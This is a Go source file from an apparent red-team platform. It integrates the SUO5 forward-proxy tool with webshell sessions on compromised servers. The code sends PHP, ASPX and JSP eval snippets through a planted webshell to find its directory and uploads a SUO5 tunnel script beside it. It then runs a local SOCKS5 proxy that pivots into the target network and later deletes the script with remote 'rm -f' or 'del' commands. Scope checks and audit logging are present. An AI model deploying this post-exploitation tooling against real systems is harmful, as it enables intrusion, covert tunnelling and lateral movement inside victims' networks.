package server

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/url"
	"os"
	"os/exec"
	"path"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/chu0119/pojun/suo5"
	"github.com/chu0119/pojun/tunnel"
	"github.com/chu0119/pojun/webshell"
)

// 10：SUO5 正向代理集成。
// SUO5 v2.2.0 服务端脚本（php/jsp/aspx）经已登记 Webshell 会话写入目标同目录，
// 本地 suo5 CLI 子进程监听 127.0.0.1 的 SOCKS5，再由平台的 ForwardProxy 前置
// 统一回环 SOCKS5+HTTP 端口并逐目标执行任务 scope 校验。
// shell_type=suo5 的已有端点/内存马会话直接使用其 URL+headers，不上传/删除目标脚本。

const (
	suo5Adapter      = "suo5"
	suo5DefaultMode  = "auto"
	suo5ReadyTimeout = 25 * time.Second
	suo5LogLimit     = 64 * 1024
)

type suo5Meta struct {
	Engine         string `json:"engine"`
	EngineVersion  string `json:"engine_version"`
	Mode           string `json:"mode"`
	ProxyAddr      string `json:"proxy_addr"`
	Suo5URL        string `json:"suo5_url"`
	Suo5RemotePath string `json:"suo5_remote_path"`
	Suo5Script     string `json:"suo5_script"`
	UpstreamAddr   string `json:"upstream_addr"`
	ShellType      string `json:"shell_type"`
	Lang           string `json:"lang"`
	SessionURL     string `json:"session_url"`
	SessionTaskID  int64  `json:"session_task_id"`
	Endpoint       bool   `json:"endpoint,omitempty"`
	CreatedBy      string `json:"created_by"`
}

type suo5Upload struct {
	Lang       string
	Script     string
	RemotePath string
	URL        string
	Client     webshell.Client
}

// --- local child process management ----------------------------------------

type suo5Process interface {
	Done() <-chan struct{}
	Err() error
	Stop() error
	PID() int
}

type suo5Launcher func(ctx context.Context, bin string, args []string, env []string, logWriter io.Writer) (suo5Process, error)

type execSuo5Process struct {
	cmd  *exec.Cmd
	done chan struct{}
	mu   sync.Mutex
	err  error
}

func (p *execSuo5Process) Done() <-chan struct{} { return p.done }

func (p *execSuo5Process) Err() error {
	p.mu.Lock()
	defer p.mu.Unlock()
	return p.err
}

func (p *execSuo5Process) PID() int {
	if p == nil || p.cmd == nil || p.cmd.Process == nil {
		return 0
	}
	return p.cmd.Process.Pid
}

func (p *execSuo5Process) Stop() error {
	if p == nil || p.cmd == nil || p.cmd.Process == nil {
		return nil
	}
	_ = p.cmd.Process.Kill()
	select {
	case <-p.done:
	case <-time.After(3 * time.Second):
	}
	return nil
}

func launchExecSuo5(_ context.Context, bin string, args []string, env []string, logWriter io.Writer) (suo5Process, error) {
	cmd := exec.Command(bin, args...)
	if len(env) > 0 {
		cmd.Env = append(os.Environ(), env...)
	}
	hideSuo5CmdWindow(cmd)
	if logWriter != nil {
		cmd.Stdout = logWriter
		cmd.Stderr = logWriter
	}
	if err := cmd.Start(); err != nil {
		return nil, err
	}
	p := &execSuo5Process{cmd: cmd, done: make(chan struct{})}
	go func() {
		err := cmd.Wait()
		p.mu.Lock()
		p.err = err
		p.mu.Unlock()
		close(p.done)
	}()
	return p, nil
}

// suo5LogBuffer is a bounded, concurrency-safe buffer for child process logs.
type suo5LogBuffer struct {
	mu  sync.Mutex
	buf []byte
	max int
}

func newSuo5LogBuffer(max int) *suo5LogBuffer {
	if max <= 0 {
		max = suo5LogLimit
	}
	return &suo5LogBuffer{max: max}
}

func (b *suo5LogBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.buf = append(b.buf, p...)
	if len(b.buf) > b.max {
		b.buf = append([]byte(nil), b.buf[len(b.buf)-b.max:]...)
	}
	return len(p), nil
}

func (b *suo5LogBuffer) String() string {
	b.mu.Lock()
	defer b.mu.Unlock()
	return string(append([]byte(nil), b.buf...))
}

// --- session / path helpers -------------------------------------------------

func suo5LangForSession(sess *webshellRow) (string, error) {
	if sess == nil {
		return "", errors.New("会话不存在")
	}
	switch webshell.NormalizeType(sess.ShellType) {
	case webshell.KindPHP, webshell.KindPHPXor, webshell.KindBehinderPHP, webshell.KindPHPEnc:
		return "php", nil
	case webshell.KindASPX:
		return "aspx", nil
	case webshell.KindJSPJS, webshell.KindJSPEnc:
		return "jsp", nil
	default:
		return "", fmt.Errorf("SUO5 正向代理暂不支持会话类型 %s（%s）；支持已登记的 suo5 端点/内存马会话，以及 php / behinder_php / phpxor / phpenc / aspx / jspjs / jspenc 等 Eval 类会话",
			sess.ShellType, sess.Lang)
	}
}

func suo5EndpointSession(sess *webshellRow) bool {
	return sess != nil && webshell.NormalizeType(sess.ShellType) == webshell.KindSuo5
}

func suo5UnsupportedReason(sess *webshellRow) string {
	if sess == nil {
		return "会话不存在"
	}
	if suo5EndpointSession(sess) {
		return ""
	}
	if _, err := suo5LangForSession(sess); err != nil {
		return err.Error()
	}
	return ""
}

func suo5PathQueryCode(shellType string) string {
	kind := webshell.NormalizeType(shellType)
	switch kind {
	case webshell.KindPHP, webshell.KindPHPXor, webshell.KindBehinderPHP, webshell.KindPHPEnc:
		return `$d='';if(isset($_SERVER['SCRIPT_FILENAME'])&&$_SERVER['SCRIPT_FILENAME']!==''){$d=@dirname($_SERVER['SCRIPT_FILENAME']);}elseif(defined('__DIR__')){$d=__DIR__;}elseif(isset($_SERVER['DOCUMENT_ROOT'])&&isset($_SERVER['SCRIPT_NAME'])){$d=rtrim($_SERVER['DOCUMENT_ROOT'],'/\\').'/'.ltrim(@dirname($_SERVER['SCRIPT_NAME']),'/\\');}echo 'SUO5PATH:'.$d;`
	case webshell.KindASPX:
		return `var __p="";try{__p=Request.PhysicalPath;}catch(e){};if(!__p){try{__p=Server.MapPath(Request.ServerVariables["SCRIPT_NAME"]);}catch(e){}};Response.Write("SUO5PATH:"+__p);`
	case webshell.KindJSPJS:
		return `var __p="";try{__p=request.getServletContext().getRealPath(request.getServletPath());}catch(e){};if(!__p||__p=="null"){try{__p=request.getSession().getServletContext().getRealPath(request.getServletPath());}catch(e){}};if(!__p||__p=="null"){try{__p=request.getRealPath(request.getServletPath());}catch(e){}};response.getWriter().print("SUO5PATH:"+__p);`
	case webshell.KindJSPEnc:
		return `var __p="";try{__p=request.getServletContext().getRealPath(request.getServletPath());}catch(e){};if(!__p||__p=="null"){try{__p=request.getSession().getServletContext().getRealPath(request.getServletPath());}catch(e){}};if(!__p||__p=="null"){try{__p=request.getRealPath(request.getServletPath());}catch(e){}};__out.print("SUO5PATH:"+__p);`
	}
	return ""
}

func extractSuo5Path(out string) string {
	const marker = "SUO5PATH:"
	i := strings.Index(out, marker)
	if i < 0 {
		return ""
	}
	rest := out[i+len(marker):]
	if j := strings.IndexAny(rest, "\r\n"); j >= 0 {
		rest = rest[:j]
	}
	rest = strings.TrimSpace(rest)
	if rest == "" || strings.EqualFold(rest, "null") {
		return ""
	}
	return rest
}

func isWindowsRemotePath(p string) bool {
	if strings.HasPrefix(p, `\\`) {
		return true
	}
	return len(p) >= 3 && ((p[0] >= 'a' && p[0] <= 'z') || (p[0] >= 'A' && p[0] <= 'Z')) && p[1] == ':' && (p[2] == '\\' || p[2] == '/')
}

func validSuo5RemoteDir(dir string) bool {
	dir = strings.TrimSpace(dir)
	if dir == "" || len(dir) > 2048 {
		return false
	}
	if strings.ContainsAny(dir, "\x00\r\n\"") {
		return false
	}
	if strings.HasPrefix(dir, "/") || strings.HasPrefix(dir, `\\`) || isWindowsRemotePath(dir) {
		return true
	}
	return false
}

func cleanRemoteDir(dir string) string {
	dir = strings.TrimSpace(dir)
	if strings.HasPrefix(dir, `\\`) {
		return strings.TrimRight(dir, `\/`)
	}
	if isWindowsRemotePath(dir) {
		if len(dir) <= 3 {
			return dir[:2] + `\`
		}
		return strings.TrimRight(dir, `\/`)
	}
	if strings.HasPrefix(dir, "/") {
		if dir == "/" {
			return "/"
		}
		return path.Clean(dir)
	}
	return dir
}

func joinRemotePath(dir, name string) string {
	dir = cleanRemoteDir(dir)
	if isWindowsRemotePath(dir) || strings.HasPrefix(dir, `\\`) {
		if strings.HasSuffix(dir, `\`) || strings.HasSuffix(dir, "/") {
			return dir + name
		}
		return dir + `\` + name
	}
	if strings.HasSuffix(dir, "/") {
		return dir + name
	}
	return dir + "/" + name
}

func remoteDeleteCommand(remotePath string) string {
	if isWindowsRemotePath(remotePath) || strings.HasPrefix(remotePath, `\\`) {
		return `del /F /Q "` + strings.ReplaceAll(remotePath, `"`, "") + `" >nul 2>&1`
	}
	return "rm -f " + shellQuote(remotePath)
}

func buildSuo5ScriptURL(sessionURL, filename string) (string, error) {
	u, err := url.Parse(strings.TrimSpace(sessionURL))
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
		return "", errors.New("会话 URL 不是有效的 http(s) 地址")
	}
	dir := path.Dir(u.Path)
	if dir == "." || dir == "" {
		dir = "/"
	}
	u.Path = strings.TrimRight(dir, "/") + "/" + filename
	u.RawPath = ""
	u.RawQuery = ""
	u.Fragment = ""
	return u.String(), nil
}

func randomSuo5Hex(nBytes int) string {
	b := make([]byte, nBytes)
	if _, err := rand.Read(b); err != nil {
		return strconv.FormatInt(time.Now().UnixNano(), 16)
	}
	return hex.EncodeToString(b)
}

func truncateTunnelText(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) <= n {
		return s
	}
	return "..." + s[len(s)-n:]
}

func (s *Server) suo5BinaryPath(ctx context.Context) (string, error) {
	if s != nil && strings.TrimSpace(s.suo5Binary) != "" {
		return s.suo5Binary, nil
	}
	dataDir := ""
	if s != nil {
		dataDir = s.dataDir
	}
	return suo5.EnsureClientBinary(ctx, dataDir)
}

// uploadSuo5ServerScript locates the target webshell directory via Eval, writes
// the matching SUO5 v2.2.0 server script next to it, and returns the resulting HTTP URL.
func (s *Server) uploadSuo5ServerScript(ctx context.Context, taskID int64, sess *webshellRow) (*suo5Upload, error) {
	if s == nil || s.m == nil || s.m.pg == nil {
		return nil, errors.New("数据库不可用")
	}
	if sess == nil {
		return nil, errors.New("会话不存在")
	}
	if ctx == nil {
		ctx = context.Background()
	}
	lang, err := suo5LangForSession(sess)
	if err != nil {
		return nil, err
	}
	scriptName, data, err := suo5.Asset(lang)
	if err != nil {
		return nil, err
	}
	ext := strings.TrimPrefix(scriptName, "suo5.")
	remoteName := "suo5_" + randomSuo5Hex(6) + "." + ext
	scriptURL, err := buildSuo5ScriptURL(sess.URL, remoteName)
	if err != nil {
		return nil, err
	}
	if err := s.webshellScopeCheck(taskID, scriptURL); err != nil {
		return nil, err
	}
	client, err := s.webshellClientForRow(ctx, sess)
	if err != nil {
		return nil, err
	}
	var remotePath string
	lockCtx, cancel := context.WithTimeout(ctx, 45*time.Second)
	defer cancel()
	err = wsSessionLocker().WithLock(lockCtx, sess.ID, func() error {
		evalCtx, ecancel := context.WithTimeout(lockCtx, 20*time.Second)
		out, eerr := client.Eval(evalCtx, suo5PathQueryCode(sess.ShellType))
		ecancel()
		if eerr != nil {
			return fmt.Errorf("定位 Webshell 所在目录失败: %w", eerr)
		}
		dir := cleanRemoteDir(extractSuo5Path(out))
		if !validSuo5RemoteDir(dir) {
			return fmt.Errorf("无法从会话定位 Webshell 所在目录（目标返回: %s）；该会话需支持 Eval 以便写入 SUO5 服务端脚本",
				truncateTunnelText(out, 160))
		}
		remotePath = joinRemotePath(dir, remoteName)
		wctx, wcancel := context.WithTimeout(lockCtx, 40*time.Second)
		defer wcancel()
		if _, werr := client.Write(wctx, remotePath, data, false); werr != nil {
			return fmt.Errorf("写入 SUO5 服务端脚本失败: %w", werr)
		}
		return nil
	})
	if err != nil {
		return nil, err
	}
	return &suo5Upload{Lang: lang, Script: scriptName, RemotePath: remotePath, URL: scriptURL, Client: client}, nil
}

func (s *Server) removeSuo5RemoteFile(ctx context.Context, sess *webshellRow, remotePath string, client webshell.Client) error {
	if s == nil || sess == nil || strings.TrimSpace(remotePath) == "" {
		return nil
	}
	if ctx == nil {
		ctx = context.Background()
	}
	if client == nil {
		c, err := s.webshellClientForRow(ctx, sess)
		if err != nil {
			return err
		}
		client = c
	}
	cctx, cancel := context.WithTimeout(ctx, 15*time.Second)
	defer cancel()
	return wsSessionLocker().WithLock(cctx, sess.ID, func() error {
		if fo, ok := client.(webshell.FileOps); ok {
			if derr := fo.Delete(cctx, remotePath); derr == nil {
				return nil
			}
		}
		if _, execErr := client.Exec(cctx, remoteDeleteCommand(remotePath)); execErr != nil {
			return execErr
		}
		return nil
	})
}

// --- launch configuration ---------------------------------------------------

func normalizeSuo5Mode(mode string) (string, error) {
	m := strings.ToLower(strings.TrimSpace(mode))
	if m == "" {
		return suo5DefaultMode, nil
	}
	switch m {
	case "auto", "full", "half", "classic":
		return m, nil
	}
	return "", fmt.Errorf("不支持的 SUO5 mode %q（支持 auto / full / half / classic）", mode)
}

func reserveLoopbackPort(avoid int) (int, error) {
	for i := 0; i < 5; i++ {
		ln, err := net.Listen("tcp", "127.0.0.1:0")
		if err != nil {
			return 0, err
		}
		port := ln.Addr().(*net.TCPAddr).Port
		_ = ln.Close()
		if port > 0 && port != avoid {
			return port, nil
		}
	}
	return 0, errors.New("无法分配本地 SOCKS5 监听端口")
}

func suo5HeaderArgs(cfg webshell.AuthConfig) []string {
	if len(cfg.Headers) == 0 {
		return nil
	}
	keys := make([]string, 0, len(cfg.Headers))
	for k := range cfg.Headers {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	var args []string
	for _, k := range keys {
		v := strings.TrimSpace(cfg.Headers[k])
		if strings.TrimSpace(k) == "" || v == "" {
			continue
		}
		args = append(args, "-H", k+": "+v)
	}
	return args
}

func buildSuo5Args(scriptURL, upstreamAddr, auth, mode string, headers []string) []string {
	args := []string{
		"-t", scriptURL,
		"-l", upstreamAddr,
		"--auth", auth,
		"--mode", mode,
		"--timeout", "10",
		"--retry", "2",
	}
	return append(args, headers...)
}

func redactSuo5Text(s, auth string) string {
	if auth != "" {
		s = strings.ReplaceAll(s, auth, "***")
	}
	return truncateTunnelText(s, 1200)
}

func waitSuo5Ready(ctx context.Context, proc suo5Process, upstreamAddr string, timeout time.Duration, logBuf *suo5LogBuffer, auth string) error {
	if proc == nil {
		return errors.New("SUO5 客户端进程未启动")
	}
	deadline := time.Now().Add(timeout)
	for {
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-proc.Done():
			msg := redactSuo5Text(logBuf.String(), auth)
			if pErr := proc.Err(); pErr != nil {
				return fmt.Errorf("suo5 客户端提前退出: %v；日志: %s", pErr, msg)
			}
			return fmt.Errorf("suo5 客户端提前退出；日志: %s", msg)
		default:
		}
		conn, err := net.DialTimeout("tcp", upstreamAddr, 300*time.Millisecond)
		if err == nil {
			_ = conn.Close()
			return nil
		}
		if time.Now().After(deadline) {
			return fmt.Errorf("等待 suo5 本地 SOCKS5 监听 %s 超时（%s）；日志: %s",
				upstreamAddr, timeout, redactSuo5Text(logBuf.String(), auth))
		}
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-time.After(150 * time.Millisecond):
		}
	}
}

const suo5ProbeReadyTimeout = 15 * time.Second

func suo5ProbeFailure(err error) error {
	if err == nil {
		return nil
	}
	detail := truncateTunnelText(strings.TrimSpace(err.Error()), 500)
	kind := "protocol"
	low := strings.ToLower(detail)
	if strings.Contains(low, "超时") || strings.Contains(low, "timeout") ||
		strings.Contains(low, "connection refused") || strings.Contains(low, "no such host") ||
		strings.Contains(low, "unreachable") || strings.Contains(low, "i/o timeout") {
		kind = "unreachable"
	}
	return &webshell.ProbeError{Kind: kind, Detail: detail}
}

// probeSuo5Endpoint validates a pre-existing SUO5 protocol endpoint / memory
// shell (or an uploaded suo5 script URL) by briefly starting the managed local
// suo5 CLI against it and pinging its loopback SOCKS5 listener.
func (s *Server) probeSuo5Endpoint(ctx context.Context, rawURL string, cfg webshell.AuthConfig) (webshell.ProbeResult, error) {
	if s == nil {
		return webshell.ProbeResult{}, errors.New("服务不可用")
	}
	if ctx == nil {
		ctx = context.Background()
	}
	rawURL = strings.TrimSpace(rawURL)
	u, err := url.Parse(rawURL)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
		return webshell.ProbeResult{}, &webshell.ProbeError{Kind: "protocol", Detail: "URL 必须是 http(s) 地址"}
	}
	binPath, err := s.suo5BinaryPath(ctx)
	if err != nil {
		return webshell.ProbeResult{}, fmt.Errorf("SUO5 客户端不可用: %w", err)
	}
	port, err := reserveLoopbackPort(0)
	if err != nil {
		return webshell.ProbeResult{}, fmt.Errorf("分配 SUO5 探活本地端口失败: %w", err)
	}
	upstreamAddr := "127.0.0.1:" + strconv.Itoa(port)
	authUser := "pj" + randomSuo5Hex(4)
	authPass := randomSuo5Hex(10)
	auth := authUser + ":" + authPass
	args := buildSuo5Args(rawURL, upstreamAddr, auth, "auto", suo5HeaderArgs(cfg))
	logBuf := newSuo5LogBuffer(suo5LogLimit)
	launcher := s.suo5Launch
	if launcher == nil {
		launcher = launchExecSuo5
	}
	proc, err := launcher(ctx, binPath, args, nil, logBuf)
	if err != nil {
		return webshell.ProbeResult{}, suo5ProbeFailure(fmt.Errorf("启动本地 suo5 客户端失败: %w", err))
	}
	defer func() {
		if proc != nil {
			_ = proc.Stop()
		}
	}()
	readyCtx, readyCancel := context.WithTimeout(ctx, suo5ProbeReadyTimeout)
	err = waitSuo5Ready(readyCtx, proc, upstreamAddr, suo5ProbeReadyTimeout, logBuf, auth)
	readyCancel()
	if err != nil {
		_ = proc.Stop()
		return webshell.ProbeResult{}, suo5ProbeFailure(err)
	}
	backend := tunnel.NewSocks5Backend(upstreamAddr, authUser, authPass)
	pingCtx, pingCancel := context.WithTimeout(ctx, 8*time.Second)
	err = backend.Ping(pingCtx)
	pingCancel()
	_ = backend.Close()
	if err != nil {
		_ = proc.Stop()
		return webshell.ProbeResult{}, suo5ProbeFailure(fmt.Errorf("SUO5 握手/本地 SOCKS5 校验失败: %w；日志: %s",
			err, redactSuo5Text(logBuf.String(), auth)))
	}
	return webshell.ProbeResult{
		ShellKind: webshell.KindSuo5,
		Lang:      "suo5",
		Message:   "SUO5 协议握手成功（平台本地 suo5 客户端已连通）",
	}, nil
}

// startSuo5Tunnel launches the local suo5 CLI as a managed child process and
// fronts its SOCKS5 listener with the platform's scope-enforcing ForwardProxy.
func (s *Server) startSuo5Tunnel(ctx context.Context, taskID int64, sess *webshellRow, name string, listenPort int, mode, createdBy string) (*tunnelRow, error) {
	if s == nil || s.m == nil || s.m.pg == nil {
		return nil, errors.New("数据库不可用")
	}
	if sess == nil {
		return nil, errors.New("会话不存在")
	}
	if listenPort < 0 || listenPort > 65535 {
		return nil, fmt.Errorf("无效的监听端口: %d", listenPort)
	}
	if ctx == nil {
		ctx = context.Background()
	}
	normMode, err := normalizeSuo5Mode(mode)
	if err != nil {
		return nil, err
	}
	if reason := suo5UnsupportedReason(sess); reason != "" {
		return nil, errors.New(reason)
	}
	if err := s.webshellScopeCheck(taskID, sess.URL); err != nil {
		return nil, err
	}
	binPath, err := s.suo5BinaryPath(ctx)
	if err != nil {
		return nil, fmt.Errorf("SUO5 客户端不可用: %w", err)
	}
	isEndpoint := suo5EndpointSession(sess)
	scriptURL := ""
	remotePath := ""
	scriptName := ""
	lang := ""
	var uploadClient webshell.Client
	if isEndpoint {
		scriptURL = strings.TrimSpace(sess.URL)
		if scriptURL == "" {
			return nil, errors.New("SUO5 端点会话 URL 为空")
		}
		scriptName = "suo5-endpoint"
		lang = "suo5"
	} else {
		upload, uerr := s.uploadSuo5ServerScript(ctx, taskID, sess)
		if uerr != nil {
			return nil, uerr
		}
		scriptURL = upload.URL
		remotePath = upload.RemotePath
		scriptName = upload.Script
		lang = upload.Lang
		uploadClient = upload.Client
	}
	cleanupUploaded := func(c context.Context) error {
		if isEndpoint || strings.TrimSpace(remotePath) == "" {
			return nil
		}
		return s.removeSuo5RemoteFile(c, sess, remotePath, uploadClient)
	}
	failWith := func(cause error) (*tunnelRow, error) {
		cctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
		_ = cleanupUploaded(cctx)
		cancel()
		return nil, cause
	}

	upPort, err := reserveLoopbackPort(listenPort)
	if err != nil {
		return failWith(fmt.Errorf("分配 SUO5 本地端口失败: %w", err))
	}
	upstreamAddr := "127.0.0.1:" + strconv.Itoa(upPort)
	authUser := "pj" + randomSuo5Hex(4)
	authPass := randomSuo5Hex(10)
	auth := authUser + ":" + authPass
	cfg := webshellParseAuth(sess)
	args := buildSuo5Args(scriptURL, upstreamAddr, auth, normMode, suo5HeaderArgs(cfg))
	logBuf := newSuo5LogBuffer(suo5LogLimit)
	launcher := s.suo5Launch
	if launcher == nil {
		launcher = launchExecSuo5
	}
	proc, err := launcher(ctx, binPath, args, nil, logBuf)
	if err != nil {
		return failWith(fmt.Errorf("启动本地 suo5 客户端失败: %w", err))
	}
	stopProc := func() {
		if proc != nil {
			_ = proc.Stop()
		}
	}
	readyCtx, readyCancel := context.WithTimeout(ctx, suo5ReadyTimeout)
	err = waitSuo5Ready(readyCtx, proc, upstreamAddr, suo5ReadyTimeout, logBuf, auth)
	readyCancel()
	if err != nil {
		stopProc()
		return failWith(err)
	}
	backend := tunnel.NewSocks5Backend(upstreamAddr, authUser, authPass)
	pingCtx, pingCancel := context.WithTimeout(ctx, 8*time.Second)
	err = backend.Ping(pingCtx)
	pingCancel()
	if err != nil {
		stopProc()
		_ = backend.Close()
		return failWith(fmt.Errorf("SUO5 本地 SOCKS5 就绪校验失败: %w；日志: %s", err, redactSuo5Text(logBuf.String(), auth)))
	}
	listenAddr := "127.0.0.1:0"
	if listenPort > 0 {
		listenAddr = "127.0.0.1:" + strconv.Itoa(listenPort)
	}
	rootCtx := s.ctx
	if rootCtx == nil {
		rootCtx = context.Background()
	}
	proxy, err := tunnel.StartForwardProxy(rootCtx, backend, tunnel.ProxyOptions{
		ListenAddr:     listenAddr,
		Checker:        s.tunnelChecker(taskID),
		ReadInterval:   50 * time.Millisecond,
		DialTimeout:    12 * time.Second,
		MaxConnections: 64,
	})
	if err != nil {
		stopProc()
		_ = backend.Close()
		return failWith(err)
	}
	addr := proxy.Addr()
	if strings.TrimSpace(name) == "" {
		name = "SUO5 正向代理 · " + sess.Name
	}
	if strings.TrimSpace(createdBy) == "" {
		createdBy = "ui"
	}
	meta, _ := json.Marshal(suo5Meta{
		Engine:         "suo5",
		EngineVersion:  suo5.Version,
		Mode:           normMode,
		ProxyAddr:      addr,
		Suo5URL:        scriptURL,
		Suo5RemotePath: remotePath,
		Suo5Script:     scriptName,
		UpstreamAddr:   upstreamAddr,
		ShellType:      sess.ShellType,
		Lang:           lang,
		SessionURL:     sess.URL,
		SessionTaskID:  sess.TaskID,
		Endpoint:       isEndpoint,
		CreatedBy:      createdBy,
	})
	row, err := s.createTunnel(tunnelInput{
		TaskID:       taskID,
		SessionID:    sess.ID,
		Adapter:      suo5Adapter,
		Kind:         tunnelKindForward,
		Name:         name,
		Status:       "running",
		EntryPort:    proxy.Port(),
		Target:       scriptURL,
		SocksAddr:    "socks5://" + addr,
		HTTPAddr:     "http://" + addr,
		PidLocal:     proc.PID(),
		MetadataJSON: string(meta),
	})
	if err != nil {
		sctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		_ = proxy.Stop(sctx)
		cancel()
		stopProc()
		_ = backend.Close()
		return failWith(fmt.Errorf("记录 SUO5 隧道台账失败: %w", err))
	}
	cleanup := func(c context.Context) error {
		if proc != nil {
			_ = proc.Stop()
		}
		_ = backend.Close()
		if err := cleanupUploaded(c); err != nil {
			return fmt.Errorf("删除目标 SUO5 脚本 %s 失败: %w", remotePath, err)
		}
		return nil
	}
	s.forwardTunnelMu.Lock()
	if s.forwardTunnels == nil {
		s.forwardTunnels = map[int64]*activeForwardTunnel{}
	}
	s.forwardTunnels[row.ID] = &activeForwardTunnel{
		TunnelID: row.ID, SessionID: sess.ID, TaskID: taskID, Adapter: suo5Adapter,
		Proxy: proxy, Backend: backend, Cleanup: cleanup, StartedAt: time.Now(),
	}
	s.forwardTunnelMu.Unlock()
	historyDetail := "SUO5 正向代理已启动（本地 suo5 CLI + 已上传服务端脚本）"
	if isEndpoint {
		historyDetail = "SUO5 正向代理已启动（已有 SUO5 端点/内存马 + 平台托管本地 suo5 CLI，未上传目标脚本）"
	}
	s.recordWebshellAudit(sess.ID, sess.TaskID, "tunnel", fmt.Sprintf("suo5_deploy %s -> %s", scriptURL, addr), historyDetail, true, 0, 200)
	return row, nil
}

// resolveForwardTunnelAdapter picks the engine for POST /api/tunnels and
// tunnel_deploy: auto uses the no-upload PHP Eval tunnel for PHP sessions and
// falls back to SUO5 for non-PHP Eval / suo5 endpoint sessions.
func resolveForwardTunnelAdapter(sess *webshellRow, requested string) (string, error) {
	if sess == nil {
		return "", errors.New("会话不存在")
	}
	req := strings.ToLower(strings.TrimSpace(requested))
	switch req {
	case "", "auto":
		if webshellSupportsPHPTunnel(sess.ShellType) {
			return "neoreg", nil
		}
		if suo5EndpointSession(sess) {
			return "suo5", nil
		}
		if _, err := suo5LangForSession(sess); err == nil {
			return "suo5", nil
		}
		if reason := webshellTunnelUnsupportedReason(sess); reason != "" {
			return "", errors.New(reason)
		}
		return "", errors.New("该会话暂不支持正向代理")
	case "neoreg", "neoreg-php", "php", "php-eval":
		if reason := webshellTunnelUnsupportedReason(sess); reason != "" {
			return "", errors.New(reason)
		}
		return "neoreg", nil
	case "suo5":
		if reason := suo5UnsupportedReason(sess); reason != "" {
			return "", errors.New(reason)
		}
		return "suo5", nil
	default:
		return "", fmt.Errorf("不支持的隧道适配器 %q（支持 auto / neoreg / suo5）", requested)
	}
}

func (s *Server) startForwardTunnelAdapter(ctx context.Context, taskID int64, sess *webshellRow, name string, listenPort int, adapter, mode, createdBy string) (*tunnelRow, error) {
	resolved, err := resolveForwardTunnelAdapter(sess, adapter)
	if err != nil {
		return nil, err
	}
	if resolved == "suo5" {
		return s.startSuo5Tunnel(ctx, taskID, sess, name, listenPort, mode, createdBy)
	}
	return s.startForwardTunnel(ctx, taskID, sess, name, listenPort, createdBy)
}
